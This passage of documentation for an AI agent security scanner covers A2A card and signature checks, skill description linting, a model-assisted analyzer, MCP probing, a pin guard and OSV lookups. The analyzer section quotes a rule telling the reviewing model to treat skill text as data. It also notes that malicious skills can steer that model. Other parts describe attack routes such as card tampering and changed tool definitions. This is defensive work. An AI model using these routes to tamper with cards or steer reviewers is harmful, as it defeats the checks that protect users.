**Proto field names.** A2A 1.0 JSON spells members in camelCase (`securityRequirements`), but protobuf's JSON reader, which `a2a-sdk` uses, also accepts a member's proto field name (`security_requirements`) and keeps the later of two spellings. The scanner reads a card the same way, so every rule judges what a protobuf client would use: a plain `http://` URL under `supported_interfaces` is `SW-A2A-004` like any other, and the finding names the member by its JSON name (`/supportedInterfaces/0/url`). A member spelled only with its proto field name is `SW-A2A-001` (`proto_field_name`): rename it. A member spelled both ways is `SW-A2A-019` (high), because readers disagree on which one is the card: a reader that knows only the JSON names keeps the camelCase spelling, a protobuf reader keeps the later one, and for an optional member such as `iconUrl` or one of a scheme's kinds such as `oauth2SecurityScheme` a protobuf reader refuses the card. So `security_requirements: []` appended after a card's requirements, which tells a protobuf client that no authentication is needed, is `SW-A2A-019` and `SW-A2A-007`. `SW-A2A-015` reads every value as served, so a credential under a spelling the reader drops is still found. **0.x members in snake_case.** Since 1.5.0 the members A2A 1.0 removed are read in their snake_case spelling too (`preferred_transport`, `additional_interfaces`, `protocol_version`, `supports_authenticated_extended_card`, `capabilities.state_transition_history`, and in a scheme of the 0.x `type` form `bearer_format`, `open_id_connect_url`, `oauth2_metadata_url`, the flow names `authorization_code` and `client_credentials` and a flow's `authorization_url`, `token_url` and `refresh_url`), the way `a2a-sdk` 0.3 reads a card: the snake_case name alone is the member, and of both spellings the camelCase one is kept whatever the order. Other clients disagree (`a2a-sdk` 1.2.3 ignores the snake_case spelling of the four top-level members, the JavaScript SDK reads camelCase only), so a 0.x member spelled only in snake_case is `SW-A2A-001` (`legacy_field_name`) and one spelled both ways is `SW-A2A-019` (`name_kept`). What it holds is judged like the camelCase member: a plain `http://` URL under `additional_interfaces` is `SW-A2A-004`, and `protocol_version` gives the card its format.

**Older cards and the checklist.** A card in the 0.2 or 0.3 shape (`SW-A2A-002`), at `/.well-known/agent.json` (`SW-A2A-003`), or with an OAuth implicit or password flow (`SW-A2A-005`) gets a migration status and a checklist in the report: `ready` (a 1.0 card with nothing left to change), `to_migrate` or `invalid` (not a card), and up to thirteen steps in a fixed order, from serving the card at `/.well-known/agent-card.json` to signing it again, the last always being to scan again. A patch number in `protocolVersion` ("1.0.1") is a checklist step, not a finding, as the specification says patch numbers SHOULD NOT be used. The OAuth implicit and password flows are deprecated in 1.0 and documented as removed, but the protocol's proto still carries them as deprecated fields, so they are a finding and not a parse error.

**Signatures.** A signed card is a JWS over the card without its `signatures`, canonicalised with RFC 8785 (`spellwarden_scan.jcs_canonicalize`). The scanner verifies ES256, ES384, ES512, RS256, RS384, RS512, PS256, PS384, PS512, `Ed25519` (RFC 9864) and `EdDSA` with an Ed25519 key, with RSA keys of at least 2048 bits. `none` and unknown algorithms are refused (`SW-A2A-011`, high). `HS256`, `HS384` and `HS512` use a secret that only the agent holds, so no one else can check them: the signature is `unverified` and the rule is `SW-A2A-017` (medium), as is Ed448, which this release does not verify. A DER-encoded ECDSA signature, as cloud KMS and HSM signing APIs return, is reported as such (`SW-A2A-011`): a JWS needs the fixed-length `R || S` form of RFC 7518 3.4. A number outside what the scanner canonicalises (an integer above 2^53) makes the signature malformed with that detail. The scanner tries up to three forms of the signed bytes (the card as served, the card as a proto-based signer writes it, and the form `a2a-sdk` signs, which also leaves out empty values) and records which one matched and which members that form does not cover (`unsigned_members`). A legacy 0.x member that no form covers (`security`, `supportsAuthenticatedExtendedCard` and the others `SW-A2A-002` lists) makes the signature `invalid` (`SW-A2A-010`), because clients still read it. So does a member spelled with its proto field name (`supported_interfaces`, `security_requirements`, `preferred_transport`): protobuf's JSON reader accepts that spelling too and the later of two spellings wins, so such a member added after signing would replace the signed one for a proto-based client. So does a whole entry of `securityRequirements` (a card's or a skill's) that no form covers: the `a2a-sdk` form leaves out only `{}`, the alternative "no authentication", which would tell clients anonymous calls are allowed. A vendor member that no form covers, and any other empty value the `a2a-sdk` form leaves out (a scheme entry with no scopes, `schemes: {"bearer": {}}`), is only listed in `unsigned_members` and the signature stays `verified`; the Markdown report names them ("verified without these members"). `a2a-sdk` 1.2.3 cannot sign an empty value, so a card that must cover one, such as a requirement with no scopes, needs a signer that signs the card as served or in the proto form.

*Which key.* The report says which kind of key verified a signature, because only one of them says who signed. With `a2a.keys` set, that file is the only trusted source: a card signed by a key that is not in it is `untrusted_key` (`SW-A2A-010`, high), whatever its `jku` says, and no `jku` is fetched. A signature verified this way says the card was signed by a key the repository's base revision trusts. Every key needs a `kid`, because keys are matched to signatures by `kid` alone; a key without one gets the notice `a2a_key_without_kid` and is never used, and a key with a private member is dropped with the notice `a2a_private_key_in_jwks`. A keys file that is named but absent from the revision read is the notice `a2a_keys_missing` (the signed cards are `unverified`); one that is present and is not a key set is the error `settings_invalid` (exit 2), because a trusted key file that cannot be read must not become no keys. Without `a2a.keys`, under `--probe` the scanner fetches the key set a signature's `jku` names (HTTPS, a public address, at most 64 KiB and 20 keys, 20 key sets per run) and says "verified with the key set the card names" (a key set that cannot be fetched or read leaves the signature `unverified` with the notice `a2a_keys_unavailable`): that says only that whoever serves the key set signed the card, and for a `jku` on the card's own host, whoever controls the host. A `jku` on a host that is neither the card's host nor a subdomain of it is `SW-A2A-013` (medium), as is a key carried in the signature header itself (`jwk`, `x5c`, `x5u`), which is never trusted. Without `--probe` and without `a2a.keys` a signed card is `unverified` with the notice `a2a_signature_unverified`, which says how to verify it.

*Merge the keys first.* On a pull or merge request `a2a.keys` and the keys file are read from the base revision, never from the request. (A scan with `--staged` reads them from the index: see "What a scan reads".) A request that adds a keys file and a signed card together is therefore verified against a base where neither exists: its cards are `unverified` on that request and verified from the next one on. Merge the keys first, or accept one unverified run.

**Remote agents.** With `--probe`, each URL in `a2a.agents` is fetched from the runner with one `GET` and no header but `Accept` and the scanner's user agent: no `Authorization`, no cookie, nothing from your repository. A URL ending in `/` is a base URL at any path: the card is at the URL followed by `.well-known/agent-card.json` (`https://host/agents/billing/` gives `https://host/agents/billing/.well-known/agent-card.json`), and a `404` or `410` there is followed by one request for `.well-known/agent.json` (`SW-A2A-003`); any other URL is the card's own address and is fetched as given, so end a URL with `/` for discovery or give the card's full URL. Addresses must be public, a redirect to another host is `SW-A2A-016`, and the requests share the probe budget (300 requests and 120 seconds for the whole run, MCP servers first). An `http://` URL is never fetched (`SW-A2A-004` when its host is public by its text; an address such as `10.0.0.5`, `localhost` or `billing.internal` is a statement of fact and gets no finding). A remote agent that cannot be fetched is the report status `failed` and the notice `a2a_fetch_failed`, never an error: its outage must not fail your build. **Findings on a remote agent's card do not fail a pull or merge request**, because that card belongs to someone else and changes on its own schedule; they are reported, uploaded and counted on every other run (push, schedule, manual, local), where a team decides whether to keep calling the agent. Without `--probe` the agents are listed as skipped with the notice `a2a_agents_need_probe`; on a request from a fork nothing is fetched.

**What is not checked.** The extended card (it needs authentication), the agent's behaviour on the wire, TLS versions and HSTS of its endpoints, caching headers, and key expiry or revocation. The specification says "Expired or revoked keys MUST NOT be used for verification" (8.4.3) but defines no way to know a key is expired or revoked: the trusted key file is your own list, so removing a key from `a2a.keys` is how a repository revokes it.

**Installing.** The scanner verifies signatures with the `cryptography` package, a compiled dependency that is imported by one module only. It installs from wheels on Linux with glibc (x86_64 and aarch64), on Linux with musl on x86_64, on macOS and on Windows. Since 1.31.0 `tree-sitter` and `tree-sitter-typescript` publish no wheel for musl on aarch64 (Alpine Linux on arm64): there `pip install spellwarden` builds the two from source and needs a C compiler, or use the Docker image, which is built for both architectures on glibc. A platform with neither a wheel nor a C compiler cannot install the scanner. The image and the Action's pinned requirements carry the same packages with their hashes. The Action runs on the Python 3.11 or newer it finds on the runner; the locked `cffi` ships wheels for Python 3.11 to 3.14 at the time of this release, so on a newer Python add `actions/setup-python` until a later scanner release.

### Description lint

Since 1.17.0 every repository scan checks the `description` of each skill it finds: the text an agent reads to decide whether to load the skill. Four checks, made without a model:

| Check | Notes a description that |
|---|---|
| `SW-LINT-001` | is missing, shorter than 40 characters or longer than 1,024 (agents read at most 1,024) |
| `SW-LINT-002` | has no use-when clause: none of "use when", "use this when", "when the user" or "triggers on", in any case |
| `SW-LINT-003` | names no trigger phrase: no quoted phrase (in straight or curly quotes or backticks) and no list of requests ("such as", "for example", "e.g.", "like", "including" or a colon, then two or more items split by a comma, the first of at most 120 characters) |
| `SW-LINT-004` | overlaps the description of another skill of the same scan: the Jaccard similarity of their word sets is 0.6 or more, after case folding and without common words such as "the", "use" and "when"; the note is on both skills, each naming the other. Since 1.30.0 skills whose `SKILL.md` bytes are identical (one skill copied into several client folders) get no overlap note among them but one note for the group, on the first folder in path order, naming the second as `other_path` and every folder (at most 10, then the count of the rest) in the message |

A missing or blank description gets `SW-LINT-001` alone. The notes are informational: they are not findings, are not baselined, and never change the exit code, a rule count or the outcome of `--fail-on`. A message never quotes the description. The JSON report's `lint` lists every skill of the scan in path order, `{"skill", "notes": [{"id", "severity": "info", "message", "other_path"}], "left_out"}`, with an empty list of notes where a description triggers none, and the notice `description_lint` counts them. The text report shows them in a "Description lint" block, the Markdown report in a "Description lint" section, and SARIF as results of level `note` with `properties.description_lint: true`, whose four descriptors follow the rules at the end of the rule table. The GitLab Code Quality report, the CycloneDX document and the upload of connected mode carry none of them, and `scan --user` does not lint.

The library returns the single-skill notes too: `scan_skill_package` puts `SW-LINT-001` to `SW-LINT-003` in `SkillScanResult.lint` (each a `spellwarden_scan.model.LintNote`), and `spellwarden_scan.lint.check(skills)` runs all four over a list of `SkillMeta(path, name, description)`; since 1.30.0 an optional fourth field `digest`, the SHA-256 hex of the skill's `SKILL.md`, puts skills with the same digest in one group (`to_dict` leaves it out when it is None). What each check means and how to fix a description: [spellwarden.ai/docs/activation-checks](https://spellwarden.ai/docs/activation-checks?utm_source=scanner&utm_medium=cli&utm_campaign=description-lint).

### Model-assisted analyzer: `--analyze`

Off by default. Since 1.17.0, `spellwarden scan --analyze` also sends each skill's SKILL.md and scripts to a model endpoint you name, for an advisory review in eight categories: `instruction_override`, `data_exfiltration`, `credential_access`, `destructive_action`, `remote_code`, `obfuscation`, `deceptive_description` and `excessive_permission`.

```
SPELLWARDEN_MODEL_KEY=... spellwarden scan . --analyze --model-endpoint https://llm.example.com/v1 --model NAME
    [--analyze-max-bytes N] [--analyze-cache DIR]
```

- **Your endpoint and your key.** `--model-endpoint` is the base URL of an OpenAI-compatible API: the request goes to `<base>/chat/completions`, or to the URL as given when it already ends that way. The key comes from the environment variable `SPELLWARDEN_MODEL_KEY` only, never a flag, so it stays out of shell history and CI logs; it is sent as `Authorization: Bearer`, and without it no `Authorization` header is sent (a local server may need none). Nothing goes to Spellwarden. The key is never written to a report, a log line, the cache or an error message: an error of the endpoint is reported by its status and its message, masked and cut to 200 characters.
- **The address rules.** `https` for any host; `http` only for a loopback address (127.0.0.1, `[::1]` or `localhost`); no user name, password, query or fragment in the URL. The endpoint may be a private address, as a local LiteLLM or Ollama server is, because it is the one origin you configured, but never a link-local address such as the cloud metadata service. No redirect is followed and no proxy is used. The client waits 10 s to connect and 120 s for the answer, and refuses an answer over 1 MiB.
- **What is sent.** SKILL.md first, then the scripts in path order: files under `scripts/`, files with an executable mode and files ending in `.py`, `.sh`, `.bash`, `.js`, `.mjs`, `.ts`, `.ps1`, `.rb` or `.pl`, among the files the skill's package hash covers (a nested skill is left out). The executable mode of a file git tracks is the one in the index, on every system. On Windows a file git does not track has no executable mode, so such a script is chosen by its directory and extension only (the notice `exec_bits_unknown` says when that applies). Every file's text is masked with `mask_credentials` before it is sent. The files sit inside a block delimited by a random boundary, the model is told that the block is data and that an instruction inside it is evidence, and the answer must repeat a nonce. The nonce checks that the reply answers this request in the schema; it does not stop a skill that tells the model to repeat it, so it is no defence against a skill that steers the model: the defences are that the result is advisory, never a finding, and that the rules judge the same skill beside it (`rules_found`).
- **What comes back.** The JSON report gains `analysis`, one entry per skill: `skill_file` (the skill file as the repository writes it, a case variant such as `skills/x/skill.md` included; span paths and SARIF locations name it the same way), `status` (`analyzed`, `no_verdict`, `incomplete` or `not_analyzed`), `package_sha256` (since 1.30.1 the identity the registry holds, with each accepted directory link folded in, the value `connected.registry.items[].identity` shows; `null` when it cannot be computed), `analyzer_version`, `model`, `measured`, `measured_on`, `way` (`endpoint`), `cached`, and for each category the `verdict` (`issue` or `none`), the `confidence` (`low`, `medium` or `high`), a `summary` of at most 300 characters, at most five quoted `spans` (`{"path", "line", "text"}`, 200 characters each) with the count left out, and `rules_found`, true when a rule found an open issue of that category in the same skill. An answer that is not one JSON object of the schema, lacks a category or the nonce, gives a category the verdict `issue` without a span or `none` with spans (`off_schema`, since 1.19.0), or quotes a span that is not at the line it names is `no_verdict` with its reason, never clean: a span must be at least 8 characters once whitespace is collapsed and backslashes are left out (`span_too_short` otherwise), and it must occur, whitespace collapsed and backslashes left out, in the lines of the file it names from that line through its own line count plus one more, or start at the nearest line at most three above or below the line it names (`span_not_in_source` otherwise); the report shows the line where the quoted text starts, and the text without the white space around it; summaries and spans are masked again. A reply that breaks the format (`not_json`, `off_schema`, `nonce_missing`, `category_missing`, `category_unknown` or `category_duplicate`) is asked once more, once at most, with a fresh nonce and at temperature 1.0 (the first request goes at temperature 0, as before), and the entry then gains `retry_reason`, the first reply's reason, beside the second reply's result; the checks stop at the first fault they find and that fault alone decides, so a reply whose first fault is a span that fails its check is not asked again, and neither is an error of the endpoint. So a skill costs at most two calls to your endpoint, and the second only when the first reply broke the format. The notice `model_assisted` counts what was analysed and how many skills were asked once more; the text, Markdown and HTML reports show each skill, with "asked once more after" and the first reply's reason when it was; SARIF lists each category with an issue as a result of level `note` with `properties.model_assisted: true` (rule ids `SW-ANALYZER-INSTRUCTION-OVERRIDE` and so on). The GitLab Code Quality report, the CycloneDX document and the upload of connected mode carry none of it, and `--analyze` cannot be used with `--user`.
- **Advisory, always.** An analysis is never a finding: its verdicts never change the exit code, a rule count, the outcome of `--fail-on` or what the baseline accepts (for a skill it could not read, see [Limits](#limits)). "No issue found by the model" is the most it says.
- **The cache.** `--analyze-cache DIR` keeps each analysed result in `DIR`, one file per package hash (the hash of the package's files, which for a skill with an accepted directory link differs from the entry's `package_sha256` since 1.30.1; the cache files of earlier releases stay usable), analyzer version and model, and reuses it (`cached: true`). A file holds the categories only, never the key, the request or the answer as sent. A cache file that cannot be read is analysed again, and a directory that cannot be written is said in the notice `model_assisted`: neither fails the scan. A file there is read back as a result, so `DIR` must be a directory you trust, and it should sit outside the scanned repository, where a change to the repository could plant one; a cached result is checked like an answer, and one with a summary, span or span count past its cap, or a credential-shaped value `mask_credentials` would still mask, is analysed again.
- **In the GitLab component.** Its inputs `analyze` (`true` or `false`), `model-endpoint` (an `https://` address without spaces or line breaks) and `model` reach `spellwarden ci-run gitlab` as `SW_ANALYZE`, `SW_MODEL_ENDPOINT` and `SW_MODEL`; with `analyze` unset or `false` the job runs the scan it ran before. No input takes the key: add it as a masked CI/CD variable `SPELLWARDEN_MODEL_KEY` (Settings, CI/CD, Variables). With `analyze: true`, an empty or malformed endpoint or model, or a missing key, stops the job with a usage error (exit 2) before the scan, and an endpoint that holds a user name, password, query or fragment is refused without being shown. A merge request from a fork gets no masked variables: there a missing key is no error, the scan runs without the analyzer, and the notice `analyzer_no_key` says so in the report and the job log.
- **Measured rates.** Analyzer version 2 was measured on 2026-12-03 on Claude Sonnet 5.5 (`claude-sonnet-5-5`, which is also the model of the Bedrock id `eu.anthropic.claude-sonnet-5-5`), on the 1,384 skills of the source-disjoint MaliciousSkillBench test split, a set no tuning had seen: detection 60.5% (508 of 839; 95% interval 57.2% to 63.8%), false positives 7.3% (40 of 545; 5.4% to 9.8%). A result of Claude Sonnet 5.5 carries `measured: true` and `measured_on`; a result of any other model says "Unmeasured model", because the rates hold only for the model and the analyzer version they were measured on. The other figures and the conditions are in the table below.

**Measured rates of analyzer version 2.** Each rate counts skills (a package that holds several skills is one, found when any of them is found), with its 95% Wilson interval. A skill is found when the model names an issue at medium or high confidence in any category.

| Figure | Detection (839 malicious) | False positives (545 harmless) |
|---|---|---|
| Claude Sonnet 5.5 only: answers by another model count as not found (the published rates) | 60.5% (508 of 839; 57.2% to 63.8%) | 7.3% (40 of 545; 5.4% to 9.8%) |
| As run: every answer counted, whichever model wrote it | 67.7% (568 of 839; 64.5% to 70.8%) | 7.3% (40 of 545; 5.4% to 9.8%) |
| Without the retry: as the published rates, and a skill asked once more counts as not found | 59.7% (501 of 839; 56.4% to 63.0%) | 7.3% (40 of 545; 5.4% to 9.8%) |
| The rules on the same set, medium or above ([table above](#measured-rates), scanner 1.30.0) | 36.1% (303 of 839; 32.9% to 39.4%) | 26.2% (143 of 545; 22.7% to 30.1%) |

- **The set.** The MaliciousSkillBench test split, source-disjoint, as the rule benchmark reads it: 1,384 skills (839 malicious, 545 harmless) from 1,436 skill directories. The analyzer was never tuned on it; its tuning used the tuning half of Spellwarden's labelled set only. One overlap: analyzer version 1 was measured once, in November 2026, on 436 skills of Spellwarden's labelled set, and 273 of those were ATR samples that the rule benchmark now measures only in this split's `atr-malicious` and `atr-benign` strata ([benchmarks/README.md](benchmarks/README.md#the-atr-samples-are-measured-once)). That measurement was never published and gave counts only, and no tuning used it. Without the two ATR strata, the published figures are detection 60.8% (497 of 818; 57.4% to 64.0%) and false positives 13.3% (12 of 90; 7.8% to 21.9%), the latter on 90 harmless skills only. The manifest of the measurement has the SHA-256 `7296e82e8a239fc69357a69bd80825b937535e91caec4aaa5ec7715d5245770f`, the `set` of the entry in `analyzer.MEASURED_MODELS`.
- **How it was run.** `scripts/measure_analyzer.py` sent each skill the request the command sends, through `claude -p` on a Claude subscription, with the model `claude-sonnet-5-5` asked and the default sampling (no temperature set), 1,424 calls in all. The command sends the first request at temperature 0 and its retry at temperature 1.0 to your endpoint, so its results can differ from the measured run.
- **Another model answered.** The subscription answered 65 malicious skills, fully or in part, with Claude Sonnet 5 instead of Claude Sonnet 5.5; 60 of them were found. They are not results of the measured model, so the published rates count those 65 as not found; the "as run" row counts them by their verdict. No harmless skill was answered by another model.
- **The retry.** 20 skills were asked once more after a reply that broke the format (12 `off_schema`, 8 `not_json`). The "without the retry" row counts them as not found: the lower bound if a retry gave nothing.
- **Not found without a verdict.** 32 malicious skills over the 120,000-byte bound were not read whole, 24 replies about malicious skills had no verdict (13 `span_too_short`, 10 `span_not_in_source`, 1 `off_schema`) and 1 call failed; each counts as not found.
- **Files the measurement did not send.** The samples were written without an executable mode, so the measured request left out a file outside `scripts/` that has none of the script extensions, even where the skill's author marked it executable. The command sends such a file when git or the file system marks it executable.
- **Per stratum, as run** (every answer counted; the strata of [benchmarks/README.md](benchmarks/README.md#the-sets)). Detection: `skillharm` 64.0% (466 of 728; 60.5% to 67.4%), `atr-malicious` 81.0% (17 of 21; 60.0% to 92.3%), `skillfortifybench-malicious` 94.4% (85 of 90; 87.6% to 97.6%). False positives: `atr-benign` 6.2% (28 of 455; 4.3% to 8.8%), `skillfortifybench-benign` 13.3% (12 of 90; 7.8% to 21.9%).
- **Reproduce.** `scripts/analyzer_rate_variants.py --manifest FILE --rows FILE --model claude-sonnet-5-5` recomputes the three analyzer rows from the measurement's `rows.jsonl` and its manifest.

How it works, what is sent and the rates: [spellwarden.ai/docs/model-assisted-analyzer](https://spellwarden.ai/docs/model-assisted-analyzer?utm_source=scanner&utm_medium=cli&utm_campaign=analyzer).

### Probing: `--probe`

Off by default. With `--probe`, the scanner also fetches the cards of the remote agents `a2a.agents` lists and the key sets the repository's signed cards name (see "Checking A2A agent cards"), under the same budget as the MCP probes, which come first. It sends the unauthenticated MCP probe of the hosted product to every remote server of an MCP configuration whose URL is `https://`, from your machine or runner, and adds the `SW-MCP` findings and the 2026-07-28 migration checklist to the report. Besides `tools/list` it asks a server that declares the capability for its prompts, resources and resource templates (`prompts/list`, `resources/list`, `resources/templates/list`, only when `tools/list` was not refused for want of a credential); since 1.16.1 it follows `nextCursor` for each list, at most 10 pages of one list and 12 later-page requests per server (see [Limits](#limits)); the prober sends no method outside a list of seven and so never `resources/read`, `prompts/get` or `tools/call`. It sends the URL and the protocol's own requests only: never a header, environment value or argument from the configuration, never an `Authorization` header or a cookie. Addresses must be public; at most 50 servers, 4 at a time, 300 requests and 120 seconds for the whole run. A URL holding a `${...}` reference is not probed. Since 1.31.0 a server declared in framework code is probed the same way, under its item `<file>#<name>`, and `lock --probe` pins its tools under that path. `--probe` is switched off on a pull or merge request from a fork or from Dependabot.

A server's answers are read as JSON. A string in them that holds a lone surrogate (a `\uD800` to `\uDFFF` escape without its pair, which JSON allows but no UTF-8 file can hold) is read with U+FFFD in its place, since 1.18.0, so the findings, the reports and the lock file show U+FFFD and the scan ends as it would without it. A pair written as two escapes is one character and is kept. Connected mode reads the service's answers the same way. When two keys of one object would become equal this way, both are kept: the later one gets U+FFFD and a number appended, so no value is dropped.

`--probe-private` (or `SPELLWARDEN_PROBE_PRIVATE=true`) also allows the private addresses of the configured servers themselves (never a link-local address such as the cloud metadata service, and never an address that a server's answer or redirect points to), but only on a local run or on a push, schedule or manual run of a protected branch or tag in GitHub Actions or GitLab CI; anywhere else it is ignored with the notice `probe_private_untrusted`, because whoever can push a revision controls the endpoints it names. It cannot be set in `.spellwarden/config.yml`.

A stdio server is never probed: `scan --probe` and `lock --probe` start no process. Since 1.31.0 `spellwarden lock --approve` starts one only when a person names it (see "The lock file").

### `spellwarden guard`: a pin guard when an MCP server starts

Since 1.31.0 `spellwarden guard` stands between an MCP client and a stdio server the repository configures. Set it as the server's command in the client's configuration: it starts the server, passes everything between the two, and withholds from the client every tool, prompt, resource, resource template and instructions text whose hash the lock file does not approve for that server, at the start of the session and on every list the server sends. A server that changes a tool after it was approved therefore loses that tool in the client until a person approves the change.

What it does and never does:

- It reads what the server sends at the start and on list requests (the `initialize` result's instructions and the `tools/list`, `prompts/list`, `resources/list` and `resources/templates/list` results), compares each definition's hash with the lock file, passes an unchanged definition through and withholds a changed or unapproved one, with a line in the client's MCP log that says what is wrong and how to approve it. A `notifications/tools/list_changed` (or its prompt and resource kin) passes through, and the list the client then asks for is checked again.
- It makes no network call of its own, holds no credential (the server gets the environment the client gave the guard) and reads no setting or environment variable of its own.
- It never reads, changes or logs a tool call, a tool result, a prompt body or a resource's contents: what the client writes is copied to the server as bytes, never parsed, and a message of the server that carries no definitions is passed as the bytes the server sent.
- It hashes each definition as `lock --probe` and `scan --probe` do (`spellwarden_scan.toolhash`), so a pin means the same in the guard, in CI and in the hosted product.

In Claude Code, `claude mcp add --scope project orders -- spellwarden guard --item .mcp.json#orders -- npx -y orders-mcp@1.4.2` writes this entry to the project's `.mcp.json` (without `--scope project`, `claude mcp add` writes to your own `~/.claude.json`, whose servers cannot be approved):

```json
{"mcpServers": {"orders": {"command": "spellwarden",
  "args": ["guard", "--item", ".mcp.json#orders", "--", "npx", "-y", "orders-mcp@1.4.2"]}}}
```

In Cursor (`.cursor/mcp.json`) the entry is the same with `"--item", ".cursor/mcp.json#orders", "--lock", "${workspaceFolder}/.spellwarden/lock.json"` before `"--"`, because the working directory Cursor gives a server is not the project's. ITEM is the server's item as the lock file names it: the configuration file's path in the repository, `#`, the server's name. Without `--lock` the guard reads `.spellwarden/lock.json` under its working directory. The entry's command must be `spellwarden` itself (any path, `spellwarden.exe` on Windows): a guard started as `python -m spellwarden_cli guard`, `uvx spellwarden guard`, `pipx run spellwarden guard` or from a shell runs in the client, but the scanner does not read through it and `lock --approve` refuses it. On Windows a server whose launcher is a `.cmd` file is configured as `cmd /c npx ...`, as the clients require: the guard starts the command it is given, never through a shell. The Claude Code and Cursor forms above follow each client's documentation; no client has been checked by hand with this release yet.

Approve what the server sends with `spellwarden lock --approve .mcp.json#orders` in the repository, read the definitions it prints, and commit `.spellwarden/lock.json` (see "The lock file"). Approving is always a person's explicit act: nothing is approved on first use.

The client sees the server with only the approved definitions in its lists. Its MCP log (the guard's standard error) shows one line per withheld definition, at most 50 per message and then the count left out:

- `spellwarden guard: withheld tool "read_order" of .mcp.json#orders: it differs from the approved definition. To approve what the server sends now, run: spellwarden lock --approve .mcp.json#orders (in /home/dev/orders)`;
- `no definition of this name is approved` for a definition the lock does not hold, `the guard could not read it (no name)` for one without its name or address, and `this server's tools were approved as one list, and the list differs; approving again pins each definition` for a pin written by `lock --probe` (format 1), which the guard compares as one list;
- at the start, when the lock file is absent or holds no pin for the item, one line saying that every definition is withheld and how to approve;
- `dropped a message of .mcp.json#orders that the guard could not read (not JSON; 212 bytes): a message it cannot read is never passed to the client.` for a message that is not UTF-8 or not JSON, holds a duplicate key or a number JSON does not allow, nests too deep or is longer than 16 MiB (at most 50 such lines a session). The request it answered, if any, waits for the client's own time-out.

The guard cannot say which field changed: the lock holds one hash per definition, not its text. The output of `lock --approve` shows each new or changed definition.

| Code | Meaning |
|---|---|
| the server's | The server's own exit code, once its output ends (a POSIX signal `n` is `128 + n`). |
| 2 | The guard did not start the server: a usage error, a lock file that cannot be read or is not valid (a pin it cannot read is never treated as no pin), or a command that cannot be started. One line on standard error says which, which also tells it apart from a server's own exit 2. |

On POSIX systems the guard passes `SIGTERM`, `SIGINT` and `SIGHUP` on to the server and keeps waiting for it; on Windows the console's events reach the server directly. When the client closes the guard's input, the guard closes the server's.

Measured with `tests/guard_timing.py`, the guard adds about 104 ms to a server's start (median of 20 starts of the fixture server, Python 3.13, on Linux 6.18.33.2-microsoft-standard-WSL2 on x86_64, measured on 2026-12-04) and about 14 ms to a 1 MiB tool result. Most of the start is the import of the scanner's engine package, which the guard needs to hash; the guard never loads the scanner's network modules.

What the guard does not do:

- It compares what the pin covers: a tool's name, description and input schema; a prompt's name, title, description and arguments; a resource's address, name, title and description. A tool's title, annotations, output schema and `_meta` are not compared, so they may change after approval without the tool being withheld.
- It hides a withheld definition from the client's lists and does not refuse a call that names it: a client that keeps an older list, or a caller that names the tool itself, still reaches the server.
- It reads every message the server sends to tell what it is, and passes tool results, prompt bodies and resource contents as the bytes the server sent; it drops a message it cannot read or one longer than 16 MiB. A result that is not a list but carries a top-level `tools`, `prompts`, `resources` or `resourceTemplates` array or an `instructions` text, which no result MCP defines does, has the definitions in it that are not approved removed.
- It does not cover what a server sends in requests of its own (sampling, elicitation).
- It does not confine the server, which runs with your permissions and could rewrite the lock file: the lock's diff in version control is what shows an approval nobody made.
- Only a server a repository's configuration declares can be approved (for Claude Code, `claude mcp add --scope project`). A guard set for a server of your own files (`~/.claude.json`, `~/.cursor/mcp.json`, Claude Desktop's configuration) starts the server and withholds every definition.
- It guards stdio servers only. A remote server's tools are compared by `scan --probe --locked` in CI and by the hosted product's re-probe, after a change happens; nothing stops the change in the session.

### Known vulnerabilities: `--osv` and `--osv-db`

Since 1.31.0 a scan can look up the npm and PyPI packages a repository pins or a server launches in the [OSV](https://osv.dev) data, and reports a package with a known vulnerability (SW-DEP-001) or a malicious-package record (SW-DEP-002). It does so only when you ask for it, in one of two ways; without either, nothing of it runs, no manifest is read for it, no network call is made and the report is the one 1.30.0 wrote.

```
spellwarden osv download DIR [--ecosystem npm|PyPI]...   # once, then on a schedule: writes DIR/osv.sqlite
spellwarden scan [PATH] --osv-db DIR                     # offline: no network call
spellwarden scan [PATH] --osv [--osv-cache DIR]          # online: each package name and version is sent to OSV.dev
```

- **Offline, `--osv-db DIR`** (or `SPELLWARDEN_OSV_DB`; never a settings key, so the scanned revision cannot choose the database the scan trusts). `spellwarden osv download DIR` downloads `npm/all.zip` and `PyPI/all.zip` from Google's `osv-vulnerabilities` bucket (about 213 MiB and 37 MiB in December 2026), checks the MD5 the server states in `X-Goog-Hash` and every entry's CRC, drops withdrawn records, and writes `DIR/osv.sqlite`; the old file is replaced only when every ecosystem asked for succeeded, and `--ecosystem npm` refreshes npm only. A scan opens the database read-only, says how old it is in every report (the notice `osv_db_age` and the report's `dependencies.database`), and a directory without a database is the error `osv_db_unusable` (exit 2). Keep DIR in a directory of your own: the files are written with your process's permissions.
- **Online, `--osv`** (or `SPELLWARDEN_OSV=true`, or `osv: true` in `.spellwarden/config.yml`; off by default). The scan sends each package name and version to OSV.dev, a Google service, through the scanner's fetcher (https, public addresses, no credentials): OSV.dev's own matcher answers each pinned version, and the scanner fetches each record it names once, from `--osv-cache DIR` when the record has not changed. On a pull or merge request from a fork or Dependabot `--osv` is off, as `--probe` is (the notice `osv_fork_disabled`); `--osv-db` still applies there, since it makes no call. When both are given, the offline database is used and no call is made. A word of a launch command line that may be an option's value (`npx --unknown-flag VALUE package`) is never sent, and is counted in the notice `osv_not_looked_up`.

What is read: the files of the table under "What a scan reads" (`package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock` v1 and Berry, `pnpm-lock.yaml` v6 and v9, `requirements*.txt` and the files they name with `-r` when those are in the scan, `pyproject.toml` when no `uv.lock` or `poetry.lock` is beside it, `uv.lock`, `poetry.lock`, `Pipfile.lock`), wherever they are in the file set but below a `node_modules`, `.venv`, `venv` or `__pycache__` directory, and the package each MCP server launches (`npx`, `bunx`, `pnpx`, `npm exec`, `pnpm dlx`, `yarn dlx`, `bun x`, `uvx`, `uv tool run`, `pipx run`, one wrapper level), in configuration files and in framework code. A package installed from a private registry is looked up under its name as if it came from the public one, so an internal package that shares a public name is matched. An unpinned requirement or launch is looked up only for records that affect every version. A workspace's own packages are the project's code and are not looked up: a `package-lock.json` link to a directory below the lock (`packages/app`), a Yarn Berry `workspace:` resolution, and the members a `uv.lock` lists under `[manifest]`; a link or an editable source outside them (`../lib`) is counted as not looked up. Not read: `package.json` (a range: its packages come from the lock file beside it or, for a workspace member, from the lock at the workspace root whose `workspaces` in `package.json` (npm, Yarn: `package-lock.json`, `npm-shrinkwrap.json`, `yarn.lock`) or `packages` in `pnpm-workspace.yaml` (pnpm: `pnpm-lock.yaml`) names its directory; with neither, the notice `osv_not_looked_up` says so and the lookup is 